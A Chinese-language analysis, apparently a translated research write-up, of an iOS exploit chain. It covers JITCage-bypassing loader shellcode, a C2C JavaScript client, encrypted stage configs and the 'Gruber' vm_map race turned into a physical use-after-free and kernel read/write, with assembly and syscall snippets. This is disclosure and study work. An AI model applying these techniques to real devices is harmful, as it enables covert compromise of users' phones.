如果找不到 `JSC::ExecutableMemoryHandle::createImpl(unsigned long)`，它将生成随机 JS 代码（基本上是一些不可折叠的数学运算）并对其进行 JIT 编译，然后读取指针链以获取函数在 JIT 区域中的指针。基于可用的函数，他们然后准备汇编来处理加载代码。这要么使用 `pacda` 或 `pacdb` 指令完成，要么使用 `xor` 和 `pacdzb`/`pacdb` 的混合完成。他们还有相同的代码作为 JS 实现，因为最初他们需要通过 JS 加载此 shellcode，然后使用它来”哈希”更大的代码段以加速。

随后创建 C2C JS 客户端。其基本机制是：稍后从 MachO 内部启动一个新线程，然后返回到 JS 代码执行。这样他们就可以通过后端缓冲区维护与 JS 的通信通道，允许他们通过 JS 进行网络操作（例如获取新的载荷或将数据发送回服务器）。C2C 客户端有八个状态：

- **初始 (0)**：C2C 在其运行循环中空闲等待命令
- **下载请求 (1)**：原生代码请求下载并将状态更改为此处
- **下载中/发送中 (2)**：C2C 接管请求并正在下载数据（或在状态 7 时发送）
- **已下载 (3)**：C2C 下载了数据并将其复制到缓冲区
- **错误 (4)**：C2C 遇到错误——在这种情况下它还会向服务器发送带有错误参数的 GET 请求
- **退出中 (5)**：这再次由原生代码设置并将退出运行循环
- **更新 DOM (6)**：C2C 将插入一个随机 div 并更新 url，然后 10 秒后再次删除它。我假设这是为了保持页面”活跃”
- **发送数据 (7)**：向服务器发送数据

框架再次验证自身不在 macOS 上运行，推测原因是该 LPE 漏洞利用仅支持 iOS。

随后他们实例化一个负责加载 MachO 阶段的新类。这将最初使用默认值链接 shellcode 并解压缩一个 base64 编码的 MachO。它还会将资源 url、ChaCha20 密钥、日志 url（此部署中为空）和用户代理写入不同的缓冲区，以便 MachO 可以访问它们。用默认值填充所有内容允许他们准确计算代码洞所需的大小。基于可用的方法，JIT 加载模块将要么通过 `ExecutableMemoryHandle::createImpl` 或 `MetaAllocator::allocate` 创建代码洞，或者如果两者都不可用，则使用 `LinkBuffer::linkCode` 和代码哈希例程来创建代码洞。然后它将调用 MachO 加载类将代码链接到创建的地址。这将连接解压缩的 MachO、加载它的 shellcode、ChaCha20 密钥、资源 url、文档 url、导航器用户代理和日志 url（此部署中为空）。shellcode 本身也在开头包含一个引用所有这些缓冲区的结构：

```
struct config
{
  uint64_t load_2_addr;
  uint64_t macho_load_addr;
  uint64_t is_zero;
  uint64_t code_addr;
  uint64_t macho_23_len;
  uint64_t resource_url_addr;
  uint64_t ChaCha20_key_addr;
  uint64_t document_url_addr;
  uint64_t data_to_load_addr;
  uint64_t useragent_addr;
  uint64_t logging_url_addr;
  uint64_t signed_pacia1716_gadget;
  uint64_t signed_pacib1716_gadget;
  uint64_t signed_pacda_gadget;
  uint64_t signed_pacdb_gadget;
  uint64_t signed_braa_x10_gadget;
  uint64_t mov_x2_x11_braa_x14_gadget_paciza;
  uint64_t jit_op_mov_x13_4911_brab_x2_x13;
  uint64_t braa_x14_pac_ctx;
  uint64_t dlsym_addr;
  uint64_t unk;
  uint64_t in_private_browsing_mode;
  uint64_t should_do_logging;
};
```

因此，shellcode 还可以访问多个签名和分支 gadget。

最后，它使用 JIT 加载模块通过调用 `LinkBuffer::linkCode` 加载此代码，用 shellcode 例程对其进行哈希，然后从 MachO 加载类获取入口点，启动 C2C 例程，并跳转到它。

#### 3.4.3. 加载器 shellcode

shellcode 的目的是将 MachO 加载到内存中，然后可选地跳转到它。它相当大，因为它必须包含完整的 MachO 解析器和加载器，以及击败 JITCage 的代码模式。这也是本节的重点，若你对 JITCage 绕过不感兴趣，可直接跳至下一节。

关于 JITCage 的公开文档十分有限；我只找到了 [Synacktiv 的这份演示文稿](https://www.synacktiv.com/sites/default/files/2022-10/attacking_safari_in_2022_slides.pdf) 以及 [Luca 的一场演讲](https://youtu.be/8mQAYeozl5I?si=XrxvWwQx5slJYQM2&t=634)。JITCage 是作为 A15 上的硬件功能引入的。一般来说，Apple 的高层想法似乎是他们想要控制攻击者可以在 JIT 代码中执行什么。常规 JIT 代码不需要执行任何系统调用，例如，所以它们会在 JIT 区域内的 SVC 指令上触发故障。类似地，它们也不允许通过 MRS 和 MSR 指令访问系统寄存器。最后，它们还想防止攻击者从 JIT 代码获得任意控制流，所以它们禁止任何 PAC 签名指令和任何未经 PAC 认证的跳转到 JIT 区域外的控制流指令。因为 JIT 区域内 IA 和 IB 签名的 PAC 密钥不同，JSC 可以锁定自己不再生成可能的”退出”路径从 JIT 区域，它确实这样做了。在启动期间，它将为 JIT 代码必须调用的所有函数生成签名，然后设置一个位来锁定自己不再签名新的函数。因此，攻击者无法生成新的 gadget 供其 JIT 代码调用。

在我看来，这段 shellcode 似乎由自定义编译器编译而成，以兼容当前运行环境，同时保持对不支持 PAC 的旧 CPU 以及没有 JITCage 的 CPU 的兼容性。为了保持与旧 CPU 的兼容性，shellcode 利用了 XPACLRI 指令在旧 CPU 上编码到 NOP 空间的事实，因此它可以用作区分器来检测 CPU 是否支持 arm8.3 PAC 扩展：

```
MOV             X30, #0xAAAAAAAAAAAAAAAA
XPACLRI
MOV             X0, #0xAAAAAAAAAAAAAAAA
CMP             X0, X30
CSET            X0, NE
```

如果 CPU 支持 PAC，XPACLRI 将清除 X30 中的 PAC 位，但在没有 PAC 的设备上它作为 NOP 执行，因此 X30 仍然是 `0xAAAAAAAAAAAAAAAA`。为了避免执行 RET 指令，使用以下代码：

```
MOV             X10, X30
MOV             X30, #0xAAAAAAAAAAAAAAAA
XPACLRI
MOV             X11, #0xAAAAAAAAAAAAAAAA
CMP             X11, X30
MOV             X30, X10
B.NE            +0x8
RET
MOV             X10, X30
BLR             X10
```

因此在非 PAC 设备上，代码将执行 RET；而在 PAC 设备上，它将执行 BLR 以返回调用者。除此之外，他们还有一个用于外部调用的辅助分发函数。这将在 x10 中获取要调用的函数指针，然后检查 JITCage 是否启用（`jit_op_mov_x13_4911_brab_x2_x13` 在配置中已填充），如果没有则剥离 PAC 位并直接跳转：

```
MOV             X11, X30
MOV             X30, X10
XPACLRI
MOV             X10, X30
MOV             X30, X11
BR              X10
```

否则必须通过间接跳转。请记住，攻击者无法生成新的 JIT 退出点，因为用于签名有效函数指针的密钥已被锁定，因此他们只能利用现有的退出点来获取调用原语。为此他们使用 JIT 操作函数 `vmEntryHostFunction`，这是一个非常简单的函数：

```
global _vmEntryHostFunction
_vmEntryHostFunction:
    jmp a2, HostFunctionPtrTag
```

翻译为以下汇编：

```
_vmEntryHostFunction
MOV             X13, #0x4911
BRAB            X2, X13
```

所以这是一个他们可以从 JIT 代码跳转到的函数，通过将 X2 设置为使用 HostFunctionPtrTag/0x4911 作为上下文签名的有效函数指针，他们可以进一步跳转到那个函数。所以分发中的流程如下：将所有参数推入栈以保留它们，跳转到 `vmEntryHostFunction`，设置然后跳转到一个 pacia 签名 gadget，该 gadget 将签名真正的目标函数指针。指向 pacia gadget 的函数指针在配置中正确签名为 `signed_pacia1716_gadget`。调用后恢复参数，然后通过 `vmEntryHostFunction` 调用真正的函数指针。

从高层来看，shellcode 将执行以下步骤：

- 通过用不同的可能端口调用 `task_info` 来暴力破解 `mach_task_self`，直到调用成功
- 设置一个大的上下文结构，包含各种辅助函数的函数指针，如链接器函数（dlsym、dlopen 等）和其他系统函数（如 `sys_dcache_flush`）
- 使用 COM 页检测 CPU 特性
- 加载 MachO 并将其注册到 objc 运行时
- 刷新数据和指令缓存
- 从 MachO 获取符号 `_process`
- 为执行做准备
- 跳转到它

#### 3.4.3.1. 补丁查找 objc 符号

（点击展开）
shellcode 使用两种有趣的策略来查找 `map_images` 的地址，它不是一个导出函数。对于第一种策略，他们将使用一个导出函数作为锚（在本例中是 `_objc_flush_caches`），然后使用 dladdr 调用直到 `dli_saddr` 改变来检测函数边界，从那里遍历 n 个函数直到找到正确的函数。对于第二种策略，他们基本上知道在 objc 数据段中 `_objc_patch_root_of_class` 紧挨着 `map_images`，所以他们将 dlsym 它，然后遍历整个数据段直到找到指向它的指针，从中可以相对读取出 `map_images` 的地址。

#### 3.4.4. 嵌入的 MachO

嵌入的 MachO 将设置与 C2C JS 客户端通信的互操作函数，并实现解析 C2C 服务器配置文件、对其采取行动的函数，检测 CPU 特性和 iOS 版本（这也会检测”不安全”环境如 Corellium），以及检测宽松沙箱和在 iTunes Store（而不是 Safari）内的代码执行。主函数然后将对 Corellium、有效 CPU 和 `hw.l2cachesize`、没有 `kern.bootargs` 和没有 `HOST_CAN_HAS_DEBUGGER` 配置进行另一次环境检查。然后生成一个新线程，该线程将自己注册为 UIBackgroundTask，以便它可以与 JS 并行运行，允许轻松的网络通信。后台任务将可选地向 C2C 服务器发送日志。

线程启动后，会从服务器下载一份配置文件。对于此捕获，那是 `7a7d99099b035b2c6512b6ebeeea6df1ede70fbb.js`。文件使用 ChaCha20 加密并使用 LZMA 压缩。只有当头部为 `0xBEDF00D` 时才进行解压缩。之后解析配置。我也写了自己的解析器，所以我们可以看看里面：

```
python3 parse_config.py ../processed_files/28_7a7d99099b035b2c6512b6ebeeea6df1ede70fbb_decompressed
elem: 0x70000 0x3 @ +0x18 (0x878)
0xf2300000 6c682a65deb7cf020dd640d130a2a73e9442ccddc441520c951620a4142605ad b'4800048658463f971e752ff93c1767e9ae7f3431.min.js'
0xf3300000 230ddaa380a7899e52be22cc926a4b7609303e14c3ed55d59049d3b20ee12974 b'b442ab113b829ff8c7bf34afa4d2d997889f308f.min.js'
0xf2400000 176f3b0d80c6c94f5bcc3e638185d1a4a057a859141b569f877468cc7bd7c149 b'5258f6e3eef3eda249179aa1122b50b03cbeea18.min.js'
0xf3400000 e6542d26109c5c3aa4f33c9ee07d69dc58ef66e81a7c20c2447cff7fe9f45a0c b'a78a94196b5d2c95865f6a8423a6b8eb86d07c6c.min.js'
0xf2700000 50a323f335f2bf4634b8f13526dc46f73d6ae15d4960d1f72e601aa4e733a7ec b'38af3c8ba461079a0edc83585023f76843066dcf.min.js'
0xf3700000 cab13d34917b6f5bdcfc69d7c668021b735a4d82b05b0918b9e228dc1860988e b'1334417664270db20af705f422878c53c8378203.min.js'
0xf2800000 6662406a17f3a38fdbbf9938d3c4c07b649ad22cf6d6f4c00bc9db96910b3817 b'226cbd845c5f470075505392be8693ec6d4f5ba3.min.js'
0xf3800000 fdd8b3940d2a06b0229d814e874095fd1fa87cb53db4699ba9dd8dd7370cf8cc b'ae7efd66ecde9e964cfe92f64e9b6461fce38f28.min.js'
0xf2900000 8360789e772f55126e9114dc7965d3162d6b7a781ddfa69be0971c66f04e6045 b'7a1cef00016b950be42f5288ead21fa6fccc3107.min.js'
0xf3900000 388976a2cdce966476ddc0f79249081ec182efc26808beb2e2e456f8c4809535 b'377bed7460f7538f96bbad7bdc2b8294bdc54599.min.js'
0xf3730000 3cb781d9c1ade5c3b54606839baa51f5c5751f73f0cd055fc101e41d467403d7 b'c8a14d79a27953242d60243ee2f505a85d9232cc.min.js'
0xf3830000 bdff99612a2aa99aef5cd7845d7f0b06a77c36d4f674fab7939799a39b8f78b1 b'1b2cbbde08f8b2330b7400abcb97c9573973e942.min.js'
0xf2750000 58199343c3811b01adda525bc08fcf135c6369fb3bdc3d52ca2374491e789f48 b'e9f898587620186e31119fbf32660f26c1e048e0.min.js'
0xf3750000 a6244c09c0588cf126ad727f75a647132543239c8b8fff5d362d56b616752327 b'f4120dc6717a489435d86943472c5a2444aac8e6.min.js'
0xa2050000 7da5f7d73e652aa782c89a883c27d0898affddf5d13b5914423a66a15ad3b319 b'f8a86cf368fdbbe294813926a2a229df041eb758.min.js'
0xa3050000 c02c657bb22d6cfc6aed70143f1fc8fbd44f33dbe6e12979d10c7891dcfc25c7 b'72a5ac816709f9c331f2b3afb76cd3d96517ea14.min.js'
0xa3060000 338bf220589af21d44e4dda167fab47c99040da951c40406ff99b5c4cc48735e b'980c77f1747afa9ac1fa5f8fbfb9e6663e9f82bb.min.js'
0xa3030000 be7efb67c5b39656f00f03b5a06593bf41bd760e5280a887f0a701226f39c3c8 b'5e89f83ec50c6223d664d3f3260ef874a3d6d796.min.js'
0xa3040000 a19b901b47f9dd7b86ca75fa1d25bd4404e9cdd2e2bf56722149fc213434f00e b'2a1d692b7b5ba793527b2c14b48db21a3e5d2c5f.min.js'
```

基本上这个配置文件包含一个类型为 `0x70000` 的元素，这也是预期的，然后在里面有一个 `<类型>`、`<ChaCha20 密钥>`、`<url>` 元组的列表。选择代码支持高位为 `0xA2000000`（arm64）和 `0xA3000000`（arm64e），以及基于 CPU 特性/Core 代的低位为 `0x30000`、`0x40000`、`0x50000` 或 `0x60000`（用于宽松沙箱情况），以及版本/型号的 `0xF1000000`（非 ARM）、`0xF2000000`（arm64）、`0xF3000000`（arm64e）和 `0x900000`、`0x800000`、`0x700000`、`0x400000` 或 `0x300000`。对于我们的捕获，选择了 `0xF3900000`。由于一个逻辑错误，“.min” 实际上被剥离了，文件以常规 .js 形式下载。所以在我们的情况下它下载 `377bed7460f7538f96bbad7bdc2b8294bdc54599.js`。解密和解压缩后我们得到以下文件：

```
elem: 0x80000 0x3 @ +0x78 (0x37e40)
elem: 0x90000 0x3 @ +0x37eb8 (0x516d0)
elem: 0xf0000 0x3 @ +0x89588 (0x2eb40)
elem: 0x70005 0x3 @ +0xb80c8 (0x2c)
elem: 0x50000 0x3 @ +0xb80f4 (0x610c)
elem: 0x90001 0x3 @ +0xbe200 (0x50a40)
elem: 0x70000 0x3 @ +0x10ec40 (0x1d4)
0x2900000 85ab5908ceb1981df3449b52155a5026561c51d6f9f599acc99c5203b14733eb b'4612aa650e60e2974a9ec37bbf922c79635b493a.min.js'
0xe2900000 b252669de4b4adc34114fdf10d75f66b3efad6280f4fcd19603f6fac5873ede2 b'4817ea8063eb4480e915f1a4479c62ec774f52ce.min.js'
```

新配置（`0x70000`）包含 PE 的条目，套件稍后将下载（`0xe2900000`）。`0x70005` 是 PE 应该注入到的进程名称（在我们的情况下是 `powerd`）。其余文件是两个 MachO，我们将在接下来详细查看。

代码随后将使用以下 id 更新配置：

- `0x70001`：资源 url
- `0x70002`：ChaCha20 密钥
- `0x70003`：文档 url
- `0x70004`：用户代理
- `0x70006`：日志 url

之后返回新配置（`0x70000`）。如果 `dyld_task_info.all_image_info_addr->jitInfo` 未填充，它将获取 `0x50000` 然后加载 `0x90001` 作为 MachO，从中解析 `_driver` 并调用该函数。这然后生成一个新上下文，由主函数进一步填充。之后它将一些内存映射为 RW，将 `0x50000` shellcode 复制到那里，保护它为可执行，并在上下文上做一些进一步的设置。之后无论 `jitInfo+0x4000` 如何都会被调用，上下文的部分被重新填充。最后加载 `0x80000` 并映射，从中检索 `_start` 然后调用此方法。`0x90000` 最终在 `0x80000` 内部被调用，然后包含主要的 LPE 和 PPL/SPTM 绕过逻辑。目前我没有对 `0x90001` 和 `0x50000` 进行任何深入分析，但将来我可能会回到它们。

#### 3.4.5. 0x80000 MachO

受时间所限，我也仅对该 MachO 进行了高层审查。它似乎是 PE 编排器，加载主 PE MachO（`0x90000`），在其上调用 `_driver` 以获取上下文，然后调用此上下文内的函数来运行 PE、PPL/SPTM 绕过，然后加载植入物。

#### 3.4.6. 0x90000 MachO

`0x90000` MachO 是主要的 PE 阶段。其中包含 Gruber（内核 LPE）和 Rocket（PPL/SPTM 绕过）。具体来说，驱动结构中 @+0x18 处的函数负责启动 LPE。它将首先初始化一个非常大的 LPE 上下文结构。然后进行一些指纹检测。为 PE 本身初始化另一个上下文，运行它，然后引导一个内核解析框架。从那里它将开始提升权限。例如，它会找到 `developer_mode_status` 和 `allows_security_research` 并覆盖它们。@+0x20 处的函数将作为 C2C 函数，向调用者导出某些命令。其中一些命令需要 PPL/SPTM 写入原语，在这种情况下会运行 Rocket 来设置一个自引用页表项，然后用于绕过 PPL/SPTM 保护。

### 3.5. 内核读写（Gruber）

Gruber 是 `vm_map` 和 `mach_make_memory_entry_64` 调用之间的竞态条件，导致 `vm_object` 上的引用计数减少，然后可以将其转化为 [pUAF](https://littlelailo.github.io/writeups/coruna.html#pUAF_explanation)，从中获得早期读取和物理映射原语。通过早期读取，他们可以解析每个要访问的虚拟地址到物理地址，然后使用物理映射原语来读写它。这也给了他们一个指向其任务结构的指针，从中可以轻松找到所有其他重要的内核结构。从那里根据版本，他们部署不同的稳定读写策略，我也将在这里描述。

#### 3.5.1. 找出漏洞

由于该漏洞极其复杂，我认为带你走一遍分析过程，比直接描述漏洞本身更容易理解。我将跳过很多设置以保持这部分简短一些，我们将在[漏洞利用部分](https://littlelailo.github.io/writeups/coruna.html#gruber_exploitation)中更深入地讨论这些。

最初，漏洞利用会寻找一个至少 18 页大的子映射（vm 深度为 1）。然后它为这些 18 页的每个竞态线程（数量取决于设备）创建内存条目端口。然后从这些端口中选择第一个用于主线程，并通过 `vm_map` 映射内存。之后他们分配一个比目标大小大一页的映射，并调用 `vm_copy` 从第一个映射创建虚拟副本到第二个映射。然后释放第一个映射。之后他们裁剪副本映射——这是通过在副本映射的最后一页上分配然后再次释放来完成的。这保证了副本映射的 `vm_entry` 只跨越它。设置完成后，漏洞利用正式开始。获取 `vm_object` 的引用计数（通过 `vm_region_recurse_64`）。这在整个漏洞利用过程中都会执行，以验证漏洞是否成功触发以及引用是否被减少。然后启动竞态线程，一旦它们就绪，它们尝试并行执行 `vm_map` 调用，而主线程执行 `mach_make_memory_entry_64` 调用。这两个调用都将第一个内存条目端口作为参数传递。`mach_make_memory_entry_64` 调用作为父条目，`vm_map` 调用映射该内存。`vm_map` 的参数是：

```
vm_address_t addr = 0;
// ...
ret = vm_map(mach_task_self(),
            &addr,
            size,
            0,
            VM_FLAGS_FIXED,
            memory_entry_port,
            0x0,
            true,
            VM_PROT_READ,
            VM_PROT_READ,
            VM_INHERIT_DEFAULT);
```

如你所见，因为 `VM_FLAGS_FIXED` 被设置且 addr 为 0，此调用将始终失败并返回 `KERN_INVALID_ADDRESS`。`mach_make_memory_entry_64` 的调用方式如下：

```
mach_make_memory_entry_64(mach_task_self(),
                        &size,
                        0x0,
                        VM_PROT_READ,
                        &new_port,
                        memory_entry_port);
```

然后再次获取 `vm_object` 的引用计数，如果它没有增加，则竞态成功，否则重新尝试。代码期望最多减少与线程数相同的引用计数，这是一个很好的指标，表明 `vm_map` 调用正在减少引用——每个 `vm_map` 调用都有能力减少一个引用。

唯一容易获得的另一个好信息是，在 iOS 17.3 中漏洞被修补时，Apple 现在在 `mach_make_memory_entry_64` 中对父条目加了锁，而之前没有（感谢 Apple 最近发布了细粒度的 XNU 源代码！）。

仍然存在的主要问题是 `vm_map` 调用运行了如此多的内核代码（数千行），以至于很难弄清楚 `mach_make_memory_entry_64` 中的什么副作用导致了引用减少。我们尝试了静态分析来弄清楚这一点，花了 50 多个小时（感谢所有在语音通话中坚持的人！），但我们就是找不到根因。随后我想到一个办法：利用 Corellium 在内核中捕获两次执行跟踪，一次在竞态成功、引用减少时，一次在失败时。然后我可以比较两个跟踪，希望通过查看它们分歧的地方，根因就会显现出来。

#### 3.5.1.1. 获取 Corellium 跟踪

（点击展开）
过去我使用过 Corellium 的 [HyperTrace](https://support.corellium.com/features/hypertrace) 功能来获取内核执行跟踪。“幸运的是”，该功能在我的 Corellium/型号/版本组合上出了问题，这导致我尝试了 [CoreXight](https://support.corellium.com/features/corexight)。这是一个基于 CoreSight 的更低级功能，允许完整的 VM 跟踪，包括用户态，这对此非常有用，因为它允许我在 `vm_map` 系统调用上对齐两个跟踪。

要启动跟踪，需连接到 Charm 控制台并执行 armtrace 命令：

```
$ rlwrap socat - /run/charmd
armtrace name:<vm name> stream:/tmp/capture.bin filter:"clear: name:<process name>" el1:1
```

这将跟踪虚拟机 `<vm name>`，过滤进程 `<process name>`，`el1:1` 指定我们要从 EL1 获取内核跟踪（而不是例如跟踪一个飞地）。跟踪将保存到 `/tmp/capture.bin`。重要的是，这会生成非常大的跟踪，这也使分析变得复杂，所以理想情况下你希望尽可能短地捕获。我基本上打开了两个面板，在第一个中快速触发，在第二个中运行我的漏洞利用重新实现直到成功，然后在第一个中快速停止跟踪（简单地发出不带任何参数的 `armtrace name:<vm name>` 将停止并保存跟踪）。

跟踪以自定义格式保存，但 Corellium 提供了一个工具（corexight）来解析它并将其作为非常大的文本文件输出。该工具还可以消费 MachO 以获取基本块信息并解析系统调用。我使用以下参数调用它：

```
corexight /tmp/capture.bin -strace /usr/share/corellium/strace/ios-arm64.csmf -global macho:/tmp/kc@0xfffffff029d04000
```

第一个参数是跟踪文件，然后是系统调用定义以允许解析那些，然后是内核的 MachO。使用 `@0xfffffff029d04000` 你可以指定 MachO 的加载地址（对于内核你可以在 UI 的设置中找到）。

跟踪看起来像这样：

```
5  1430 gruber           51072 > 0x00000001df14c1d4 mach_msg2 (...)
 5  1430 gruber           51072 0xfffffff02aacb474-0xfffffff02aacb477
 5  1430 gruber           51072 0xfffffff02aacb478-0xfffffff02aacb4bb
 5  1430 gruber           51072 0xfffffff02aacc560-0xfffffff02aacc563
```

我使用以下 grep 链对跟踪结果进行了预过滤：`| grep gruber | grep -v "# exception" | grep -v "simulator break" | grep -v "now running in" | gzip`，因为 corexight 只在 Linux 上运行，我想在我的 Mac 上分析跟踪。我基本上只过滤我的进程，过滤掉所有中断和异常，然后 gzip 结果以将其传到我的 Mac 上。

我的最终跟踪在开头存在一处微小差异（可能是系统调用入口期间的某些操作），但随后二者便严重分歧。寻找到分歧点之前的地址直接带我找到了根因。30 分钟的动态分析击败了 50 多小时的静态分析，所以如果你有可能这样做，我只能推荐这种方法。

所以感谢动态分析和跟踪，我们知道流程在 `vm_object_copy_strategically` 函数中分歧。这是一个辅助函数，它告诉调用者如何执行 `vm_object` 的副本。基本上，在 `vm_map` 流程中的这一点，内核需要决定如何为即将创建的映射提供后备内存。该函数将根据 `vm_object` 的 `copy_strategy` 字段告诉调用者执行快速（`MEMORY_OBJECT_COPY_SYMMETRIC`）或慢速（`MEMORY_OBJECT_COPY_DELAY`）副本。为了使竞态成功，此函数需要将 `copy_strategy` 字段视为 `MEMORY_OBJECT_COPY_SYMMETRIC`，这将导致 `vm_map` 调用 `vm_object_copy_quickly`，但在此调用之前，`mach_make_memory_entry_64` 中的代码需要将 `copy_strategy` 更改为 `MEMORY_OBJECT_COPY_DELAY`。在这种情况下，`vm_object_copy_quickly` 将失败并返回错误，但外部调用代码没有检查返回值并盲目假设副本成功。在 `vm_object_copy_quickly` 成功的情况下，它将使 `vm_object` 的引用计数增加一，因此 `vm_map` 代码（盲目信任它成功）将在调用后无条件减少一个引用。在失败情况下，这导致引用计数减少过多。

#### 3.5.2. Gruber 根因分析

`mach_make_memory_entry_64` 没有对父内存条目加锁，这允许它在锁外更改 `vm_object` 的 `copy_strategy` 字段。如果竞态窗口正确对齐，并行的 `vm_map` 调用将在 `vm_object_copy_strategically` 调用期间将 `copy_strategy` 视为 `MEMORY_OBJECT_COPY_SYMMETRIC`，并决定调用 `vm_object_copy_quickly`，基于其返回值。但由于 `copy_strategy` 可以被更改为 `MEMORY_OBJECT_COPY_DELAY`，对 `vm_object_copy_quickly` 的调用可能会失败。`vm_map` 中的外部代码假设对 `vm_object_copy_quickly` 的调用总是成功并无条件减少了一个引用，在失败情况下这导致减少了一个过多的引用，然后可以将其转化为 pUAF。

#### 3.5.3. 漏洞利用

高层准备步骤是为 pUAF 准备物理页空闲池，并准备映射和 Mach 端口以便能够喷射 `vm_map_entry` 和 `vm_object` 对象。为此漏洞利用使用带有 `MACH_MSG_VIRTUAL_COPY` OOL 描述符的 `mach_msg`。

为了保证正确触发漏洞，他们最初创建了足够的内存条目端口（等于竞态线程数）来引用 `vm_object` 至少与竞态线程可以减少的引用次数相同，以便在成功触发漏洞后仍然有 4 个引用，即使所有竞态线程都赢了。因此，在获取 `vm_object` 的引用计数后，他们使用这些端口减少足够的引用以降到 4 个引用。从设置中他们还有一个映射的 CoW 副本。通过将其换入，他们再减少两个引用。最后两个引用通过释放 `mach_make_memory_entry_64` 调用返回的端口来减少。这将以一种仍然留下指向映射物理页的悬空 PTE 的方式释放 `vm_object`，但将表示映射的 `vm_page` 返回到空闲池，这是一个经典的 pUAF 场景。对于较旧的 iOS 版本，漏洞利用的工作方式略有不同，这让我认为 CoW 换入将对象降到 2 个引用是触发机制的重要部分，但我对 vm 子系统内部的知识不够深入，无法确定这一点。他们现在有两个 UAF：他们想要的 pUAF，以及 `vm_object` 上的 UAF（因为 `vm_entry` 仍然指向它）。为了解决后者，他们尝试通过简单的 `vm_allocate` 调用喷射对象来重新分配 `vm_object`。具体来说，他们在这里传递 `VM_FLAGS_PURGABLE`，我假设这是为了避免从空闲池为这些对象分配物理页。为了知道他们已经成功重新分配了 `vm_object`，他们利用了 `VM_REGION_SUBMAP_INFO` 中的 `object_id_full` 只是 `vm_object` 的混淆指针这一事实。因此通过获取映射的 `VM_REGION_SUBMAP_INFO`（通过 `vm_region_recurse_64`）并查看 `object_id_full`，当 ID 匹配时他们可以知道是否成功重新分配了 `vm_object`。他们还尝试观察某种模式……

他们的下一步是使用内核对象重新分配 pUAF 的内存。为此在下一步中他们想要一个干净的物理页空闲列表，或者更确切地说知道内核何时开始消耗他们的页面。因此他们将分配内存并在其上放置一个标记，然后观察 pUAF 映射以查看标记是否出现，并在循环中继续直到它出现。

他们触发漏洞两次：一次使用 `mach_make_memory_entry_64`，第二次使用 `mach_msg` 调用来喷射 `vm_object` 和 `vm_entry`。然后他们通过模式匹配在 pUAF 映射上检测它们。对于 `vm_object` 他们：验证引用计数不超过 0x80、pp 链表是否合理、某些位域是否正确设置、最后大小是否匹配。他们只在第一个条件上拒绝，因为他们无法保证他们的 `vm_object` 是页面上的第一个或者是否是外来的，但然后使用其他检查来验证它是他们的。

对于 `vm_entry` 他们验证 `links.prev` 看起来像内核指针，以及他们的内存标记（`0xcc`）是否与喷射条目中的匹配。然后检查 `links.start` 和 `links.end` 是否都指向正确的映射，以及条目在红黑树中没有子条目。

#### 3.5.4. 早期读取

对于早期读取，他们将接收持有 OOL 描述符的 mach 消息，直到观察到 `vm_entry` 内的地址变为接收到的 OOL 描述符指向的地址。这意味着他们现在收到了正确的 mach 消息。如果他们没有观察到变化，他们将立即释放内存以避免进程使用过多内存；在识别出正确的消息后，他们将销毁所有其他消息。接收后，`vm_entry` 从 mach 消息内的副本映射移动到进程的 `vm_map`。然后漏洞利用可以对条目进行以下更改：将 `links.next` 指向他们想要读取的地址（加上偏移），通过将 `links.end` 减少一页来截断映射。此外，他们还通过设置 `links.prev->links.next = links.next` 从红黑树中移除条目。

然后他们在现在裁剪的页面上调用 `vm_region_64`。这导致 `vm_map_lookup_entry` 在遍历红黑树时找不到条目。`vm_map_lookup_entry` 的行为是返回在遍历期间当前条目的地址超过目标地址之前看到的最后一个条目。另一方面，`vm_region_64` 将返回下一个可用地址的信息。所以如果你例如在 `0x0` 上调用 `vm_region_64` 但只有 @ `0x4000` 的映射，它会将地址设置为 `0x4000` 并返回 `0x4000` 处条目的信息。要达到此行为，它有以下代码：

```
if (!vm_map_lookup_entry(map, start, &tmp_entry)) {
    if ((entry = tmp_entry->vme_next) == vm_map_to_entry(map)) {
        vm_map_unlock_read(map);
        return KERN_INVALID_ADDRESS;
    }
} else {
    entry = tmp_entry;
}
```

所以如果查找失败（从而返回它看到的最后一个条目），它将取 `tmp_entry->vme_next` 来获取下一个条目。在流程中他们然后完全控制了条目，幸运的是代码只从条目中复制信息而不对其进行任何其他验证，给了他们一个不错的读取原语：

```
start = entry->vme_start;
basic->offset = VME_OFFSET(entry);
basic->protection = entry->protection;
basic->inheritance = entry->inheritance;
basic->max_protection = entry->max_protection;
basic->behavior = entry->behavior;
basic->user_wired_count = entry->user_wired_count;
basic->reserved = entry->is_sub_map;
*address_u = vm_sanitize_wrap_addr(start);
*size_u    = vm_sanitize_wrap_size(entry->vme_end - start);
```

`basic` 这里是返回到用户态的结构。读取后他们恢复原始值。

#### 3.5.5. 物理映射原语

对于物理映射原语，他们将使用他们能找到的第一个 `vm_object`。从中他们剥离 `internal` 和 `alive` 标志，然后添加 `phys_contiguous` 和 `pager_initialized` 标志，并将 `vou_shadow_offset` 设置为他们想要映射的物理地址。然后他们可以通过 `vm_map` 映射此 `vm_object`，由于他们设置的标志，它将映射在 `vou_shadow_offset` 中指定的物理地址。从那里他们可以修改它。他们似乎然后进一步将其升级到另一个 `vm_object`，我不确定这样做的原因是什么。对于这个 `vm_object`，他们将偏移设置为 0，将 `vou_size` 设置为 -1。从那时起，他们可以通过在 `vm_map` 调用中将偏移设置为所需的物理地址来映射任何物理地址。

#### 3.5.6. 进一步升级

他们可以读取 `vou_owner` 来获取他们的任务，从那里他们可以轻松解析其端口空间中的任何端口。我没有仔细逆向函数的其余部分，但其余部分似乎主要是清理所有对象以及导出原语以便常规读写函数可以使用它们。

#### 3.5.7. 稳定读写策略

他们实现了 5 种不同的写入策略：通过 tfp0、通过 IOSurface（选择器 33）、通过管道缓冲区、通过 ioctl（FIOSETOWN）、通过他们的映射原语。他们没有使用最初设置的偏移量的映射原语，而是需要为此修改内核结构（我再次真的不理解为什么他们在这里复制原语）。为此他们需要一个 64 位内核写入。为此他们将在设置期间首先从 SpringBoard 窃取 IOGPU 端口，然后使用它创建一个 IOGPU 对象。然后他们使用原始映射原语映射此对象，并使用 `IOGPUDeviceUserClient::s_delete_resource -> IOGPUDevice::delete_resource -> IOGPUResource::sharedRelease -> IOGPUDevice::decrement_allocated_size` 作为 64 位递减原语来执行该写入。不确定为什么这种间接是必要的。

